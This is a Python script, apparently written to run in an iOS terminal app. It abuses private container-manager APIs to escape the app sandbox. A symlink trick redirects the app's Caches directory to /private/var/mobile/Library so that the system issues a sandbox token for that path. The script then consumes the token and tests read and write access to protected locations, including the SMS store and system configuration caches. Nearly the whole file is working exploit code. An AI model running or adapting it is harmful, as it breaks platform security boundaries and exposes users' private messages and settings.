#!/usr/bin/env python3
"""mg_probe.py v3.2 — subprocess-isolated probe for mobile/Library + ConfigurationFiles"""
import ctypes, errno, os, sys

LIB = "/private/var/mobile/Library"
CF  = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/ConfigurationFiles"
CF2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]


def q(klass, groups=None, part=None, flags=None):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if groups is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def stage(n, name):
    print("\n>>> STAGE %d: %s" % (n, name), flush=True)


def try_read(p, label):
    try:
        with open(p, "rb") as f:
            f.read(1)
        print("  %-40s READ=OK" % label, flush=True)
    except OSError as e:
        print("  %-40s READ=ERR %d (%s)" % (label, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)


def try_write(d, label):
    f = d + "/.probe_w"
    try:
        os.unlink(f)
    except OSError:
        pass
    try:
        fd = os.open(f, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        os.close(fd)
        try:
            os.unlink(f)
        except OSError:
            pass
        print("  %-40s WRITE=OK" % label, flush=True)
    except OSError as e:
        print("  %-40s WRITE=ERR %d (%s)" % (label, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)


def main_probe():
    stage(1, "baseline stat")
    for p, lbl in [(LIB, "LIB"), (LIB + "/Caches", "LIB/Caches"),
                   (LIB + "/Preferences", "LIB/Preferences"),
                   (CF, "CF"), (CF2, "CF2")]:
        try:
            st = os.stat(p)
            print("  OK  %-20s size=%d dir=%s" % (lbl, st.st_size, os.path.isdir(p)), flush=True)
        except OSError as e:
            print("  ERR %-20s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

    stage(2, "class 0..11 no group (safe range)")
    app_cls = app_path = None
    for k in range(0, 12):
        p, t, e = q(k)
        tl = len(t) if t else 0
        tag = ""
        if p and "/Data/Application/" in p:
            tag = " <-- APP_DATA"
        elif p and "/Shared/AppGroup/" in p:
            tag = " (APP_GROUP)"
        elif p and "/Shared/SystemGroup/" in p:
            tag = " (SYS_GROUP)"
        print("  class=%2d tok=%d %s %s%s" % (k, tl, p, e or "", tag), flush=True)
        if p and "/Data/Application/" in p and app_cls is None:
            app_cls, app_path = k, p

    stage(3, "class 12..20 (risky, isolated in child)")
    for k in range(12, 21):
        p, t, e = q(k)
        print("  class=%2d tok=%d %s %s" % (k, len(t) if t else 0, p, e or ""), flush=True)

    stage(4, "class 0..15 + group.libterm")
    for k in range(0, 16):
        p, t, e = q(k, groups=["group.libterm"])
        tl = len(t) if t else 0
        if tl or p:
            print("  class=%2d tok=%d %s %s" % (k, tl, p, e or ""), flush=True)

    stage(5, "class 7 + part 0..4 + flags")
    for part in range(0, 5):
        for flags in [0x900000001, 0x8100000000]:
            p, t, e = q(7, groups=["group.libterm"], part=part, flags=flags)
            print("  part=%d flags=%s tok=%d %s" % (part, hex(flags), len(t) if t else 0, p), flush=True)

    stage(6, "part 5..7 (risky, isolated in child)")
    for part in range(5, 8):
        for flags in [0x900000001, 0x8100000000]:
            p, t, e = q(7, groups=["group.libterm"], part=part, flags=flags)
            print("  part=%d flags=%s tok=%d" % (part, hex(flags), len(t) if t else 0), flush=True)

    stage(7, "symlink trick")
    tok = None
    if app_path:
        caches = app_path + "/Library/Caches"
        bak = caches + ".probe_bak"
        os.makedirs(os.path.dirname(caches), exist_ok=True)
        if os.path.lexists(bak):
            os.unlink(bak)
        if os.path.islink(caches):
            os.unlink(caches)
        if not os.path.exists(caches):
            os.makedirs(caches)
        try:
            os.rename(caches, bak)
            os.symlink(LIB, caches)
            print("  symlink: %s -> %s" % (caches, LIB), flush=True)
            for part in [0, 1, 2, 3, 4]:
                for flags in [0x8100000000, 0x900000001]:
                    p, t, e = q(app_cls or 7, groups=["group.libterm"], part=part, flags=flags)
                    tl = len(t) if t else 0
                    tp = [x for x in (t or "").split(";") if x.startswith("/")]
                    match = any(LIB in x for x in tp)
                    if tl > 0 or match:
                        print("  part=%d flags=%s tok=%d paths=%s%s" % (
                            part, hex(flags), tl, tp[:1], " <-- MATCH" if match else ""), flush=True)
                    if match:
                        tok = t
                        break
                if tok:
                    break
        finally:
            if os.path.islink(caches):
                os.unlink(caches)
            if os.path.lexists(bak):
                os.rename(bak, caches)
            print("  restored", flush=True)
    else:
        print("  no APP_DATA found, skipping", flush=True)

    stage(8, "consume + read/write tests")
    handles = []
    if tok:
        h = libc.sandbox_extension_consume(tok.encode())
        print("  consume -> handle=%d" % h, flush=True)
        if h >= 0:
            handles.append(h)

    print("\n  READ tests:", flush=True)
    for p, lbl in [(LIB, "LIB"), (LIB + "/Caches", "LIB/Caches"),
                   (LIB + "/Preferences", "LIB/Preferences"),
                   (LIB + "/SMS", "LIB/SMS"), (CF, "CF"), (CF2, "CF2")]:
        try_read(p, lbl)

    print("\n  WRITE tests:", flush=True)
    try_write(LIB, "LIB")
    try_write(LIB + "/Preferences", "LIB/Preferences")
    try_write(CF, "CF")

    for h in handles:
        libc.sandbox_extension_release(h)
        print("  released %d" % h, flush=True)

    print("\n=== PROBE COMPLETE ===", flush=True)


if __name__ == "__main__":
    if "--child" in sys.argv:
        try:
            main_probe()
            sys.exit(0)
        except BaseException as e:
            print("[CHILD] exception: %r" % (e,), flush=True)
            sys.exit(1)

    print("=" * 60, flush=True)
    print("v3.2 probe (subprocess-isolated)", flush=True)
    print("=" * 60, flush=True)

    rc = None
    try:
        import subprocess
        rc = subprocess.call([sys.executable, "-u", __file__, "--child"])
    except Exception as e:
        print("[PARENT] subprocess failed: %r" % (e,), flush=True)
        print("[PARENT] trying os.system fallback...", flush=True)
        rc2 = os.system("%s -u %s --child" % (sys.executable, __file__))
        if os.WIFSIGNALED(rc2):
            rc = -os.WTERMSIG(rc2)
        elif os.WIFEXITED(rc2):
            rc = os.WEXITSTATUS(rc2)
        else:
            rc = rc2

    if rc is None:
        print("\n[PARENT] no exit status obtained", flush=True)
    elif rc < 0:
        sig = -rc
        names = {11: "SIGSEGV", 10: "SIGBUS", 6: "SIGABRT", 9: "SIGKILL",
                 4: "SIGILL", 8: "SIGFPE", 5: "SIGTRAP", 13: "SIGPIPE"}
        print("\n[PARENT] child killed by signal %d (%s)" % (sig, names.get(sig, "?")), flush=True)
        print("[PARENT] check LAST STAGE printed above — that's where it crashed", flush=True)
    elif rc == 0:
        print("\n[PARENT] child exited cleanly", flush=True)
    else:
        print("\n[PARENT] child exited code=%d" % rc, flush=True)